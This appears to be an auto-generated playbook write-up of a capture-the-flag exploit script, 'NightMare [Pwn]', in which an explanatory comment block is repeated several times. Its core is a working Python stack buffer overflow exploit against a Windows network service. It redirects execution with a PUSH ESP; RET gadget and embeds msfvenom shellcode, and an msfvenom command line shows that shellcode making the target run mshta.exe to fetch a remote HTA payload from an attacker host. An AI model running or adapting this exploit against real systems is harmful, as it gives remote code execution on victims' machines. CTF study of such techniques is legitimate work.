# NightMare [Pwn]

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B777410C70790EE5`
> Repository: casp3r0x0/NCSC-JO-2025
> Original path: NightMare [Pwn]/exploit.py
> Source: https://github.com/casp3r0x0/NCSC-JO-2025/blob/8db575a3fcc0490d746b4215679860b1495b2d5e/NightMare%20[Pwn]/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** NCSC JO 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 in real windows application you will not find a simple gadget like jmp esp DEP /ASLR is disabled here our state after crash ? is :  ESP is point to shellcode we can control EIP our goal is make EIP point to ESP (our shellcode) we need a gadget that we can execute to make the EIP point to ESP after search we can find PUSH ESP; RET; why ? push esp --> will first push the ESP address to the stack now stack have the address of the ESP at the TOP RET --> will pop the first DOWRD from the stack to EIP which will be the address of the ESP that we pushed now EIP is point to ESP (our shellcode) shellcode will start executing why msfvenom mshta ? we need a shellcode that achive code execution before the process crash using simple reverse shell will not work Target configuration # Create socket connection # Create payload: 207 'A's + address 0x4010e3

## Concept

!/usr/bin/env python3 in real windows application you will not find a simple gadget like jmp esp DEP /ASLR is disabled here our state after crash ? is :  ESP is point to shellcode we can control EIP our goal is make EIP point to ESP (our shellcode) we need a gadget that we can execute to make the EIP point to ESP after search we can find PUSH ESP; RET; why ? push esp --> will first push the ESP address to the stack now stack have the address of the ESP at the TOP RET --> will pop the first DOWRD from the stack to EIP which will be the address of the ESP that we pushed now EIP is point to ESP (our shellcode) shellcode will start executing why msfvenom mshta ? we need a shellcode that achive code execution before the process crash using simple reverse shell will not work Target configuration # Create socket connection # Create payload: 207 'A's + address 0x4010e3

## Objective

Use the documented NightMare [Pwn] script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- NightMare [Pwn]
- binary_exploitation
- Python

## Tools

python

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 in real windows application you will not find a simple gadget like jmp esp DEP /ASLR is disabled here our state after crash ? is :  ESP is point to shellcode we can control EIP our goal is make EIP point to ESP (our shellcode) we need a gadget that we can execute to make the EIP point to ESP after search we can find PUSH ESP; RET; why ? push esp --> will first push the ESP address to the stack now stack have the address of the ESP at the TOP RET --> will pop the first DOWRD from the stack to EIP which will be the address of the ESP that we pushed now EIP is point to ESP (our shellcode) shellcode will start executing why msfvenom mshta ? we need a shellcode that achive code execution before the process crash using simple reverse shell will not work Target configuration # Create socket connection # Create payload: 207 'A's + address 0x4010e3

**Expected:** The script's inputs and assumptions match the target.

### exploitation: NightMare [Pwn]

Run the documented NightMare [Pwn] script with challenge-specific values.

```python
#!/usr/bin/env python3
# in real windows application you will not find a simple gadget like jmp esp 
# DEP /ASLR is disabled here 
# our state after crash ? is :  ESP is point to shellcode 
# we can control EIP 
# our goal is make EIP point to ESP (our shellcode)
# we need a gadget that we can execute to make the EIP point to ESP 
# after search we can find PUSH ESP; RET; 
# why ? 
# push esp --> will first push the ESP address to the stack now stack have the address of the ESP at the TOP 
# RET --> will pop the first DOWRD from the stack to EIP which will be the address of the ESP that we pushed 
# now EIP is point to ESP (our shellcode)
# shellcode will start executing 
# why msfvenom mshta ? 
# we need a shellcode that achive code execution before the process crash using simple reverse shell will not work 

import socket
import struct

# Target configuration
HOST = "{target_ip}"  # Change to target IP
PORT = 9999                 # Change to target port

def exploit():
    try:
        # Create socket connection
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        
        # Create payload: 207 'A's + address 0x4010e3
        buffer = b'A' * 207
        # eip = b'BBBB'
        eip = struct.pack('<I', 0x101020e3) # push esp ; ret ;
        # esp = b'CCCC' 
        # badchars = \x00
        # msfvenom -p windows/exec CMD="mshta.exe http://{target_ip}:8080/bY9wqgbzzM4ee.hta" -f py -v esp -b "\x00" EXITFUNC=thread   
        # use windows/misc/hta_server
        esp =  b"\x90" * 16  # NOP sled
        esp += b"\xdb\xc2\xd9\x74\x24\xf4\x5b\x29\xc9\xb1\x3d\xba"
        esp += b"\x3c\x6d\xa3\xda\x31\x53\x17\x03\x53\x17\x83\xd7"
        esp += b"\x91\x41\x2f\xdb\x82\x04\xd0\x23\x53\x69\x58\xc6"
        esp += b"\x62\xa9\x3e\x83\xd5\x19\x34\xc1\xd9\xd2\x18\xf1"
        esp += b"\x6a\x96\xb4\xf6\xdb\x1d\xe3\x39\xdb\x0e\xd7\x58"
        esp += b"\x5f\x4d\x04\xba\x5e\x9e\x59\xbb\xa7\xc3\x90\xe9"
        esp += b"\x70\x8f\x07\x1d\xf4\xc5\x9b\x96\x46\xcb\x9b\x4b"
        esp += b"\x1e\xea\x8a\xda\x14\xb5\x0c\xdd\xf9\xcd\x04\xc5"
        esp += b"\x1e\xeb\xdf\x7e\xd4\x87\xe1\x56\x24\x67\x4d\x97"
        esp += b"\x88\x9a\x8f\xd0\x2f\x45\xfa\x28\x4c\xf8\xfd\xef"
        esp += b"\x2e\x26\x8b\xeb\x89\xad\x2b\xd7\x28\x61\xad\x9c"
        esp += b"\x27\xce\xb9\xfa\x2b\xd1\x6e\x71\x57\x5a\x91\x55"
        esp += b"\xd1\x18\xb6\x71\xb9\xfb\xd7\x20\x67\xad\xe8\x32"
        esp += b"\xc8\x12\x4d\x39\xe5\x47\xfc\x60\x60\x99\x72\x1f"
        esp += b"\xc6\x99\x8c\x1f\x77\xf2\xbd\x94\x18\x85\x41\x7f"
        esp += b"\x5d\x69\xa0\x55\xa8\x02\x7d\x3c\x11\x4f\x7e\xeb"
        esp += b"\x56\x76\xfd\x19\x27\x8d\x1d\x68\x22\xc9\x99\x81"
        esp += b"\x5e\x42\x4c\xa5\xcd\x63\x45\xc8\x82\xf3\x12\x73"
        esp += b"\x4b\x61\xa3\x16\xb3\x01\x27\xac\xc3\xeb\xe8\x63"
        esp += b"\x15\x35\xc5\x55\x64\x73\x11\x87\xb7\x4e\x51\xf9"
        esp += b"\x86\x82\xa9\x3f\xd1\xd2\xf1\x0f\x0e\x71\x5b\x56"
        esp += b"\x27\x04\x3c\xca\xbd\x9c\x8f\x3e\x27\x04\x3e\x56"
        esp += b"\xd3\xa7\x3e"

         
        payload = buffer + eip + esp + b'\x90' * (1000-(len(esp) + len(eip) + len(buffer)))
        
        # with open("payload.bin", "wb") as f:
        #     f.write(payload)
        # print("[+] Payload saved to payload.bin")
        # print(f"[+] Buffer: {len(buffer)} 'A' characters")
        print(payload)
        print(f"[+] Connecting to {HOST}:{PORT}")
        print(f"[+] Sending payload of {len(payload)} bytes")
        print(f"[+] Buffer: {len(buffer)} 'A' characters")
        print(f"[+] Return address: 0x101020e3")
        
        # Wait for "input:" prompt from target
        print("[+] Waiting for 'input:' prompt...")
        data = b''
        while b'input:' not in data.lower():
            chunk = s.recv(1024)
            if not chunk:
                print("[-] Connection closed before receiving 'input:' prompt")
                return
            data += chunk
            print(f"[+] Received: {chunk.decode('utf-8', errors='ignore')}")
        
        input("Press Enter to continue...")  # Pause before sending
        # Send the payload
        s.send(payload)
        
        # Receive response (optional)
        try:
            response = s.recv(1024)
            print(f"[+] Response: {response}")
        except:
            print("[-] No response received")
        
        s.close()
        print("[+] Exploit sent successfully")
        
    except ConnectionRefusedError:
        print(f"[-] Connection refused to {HOST}:{PORT}")
    except Exception as e:
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    exploit()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `casp3r0x0/NCSC-JO-2025`
- Path: `NightMare [Pwn]/exploit.py`
- Commit: `8db575a3fcc0490d746b4215679860b1495b2d5e`
- URL: https://github.com/casp3r0x0/NCSC-JO-2025/blob/8db575a3fcc0490d746b4215679860b1495b2d5e/NightMare%20[Pwn]/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
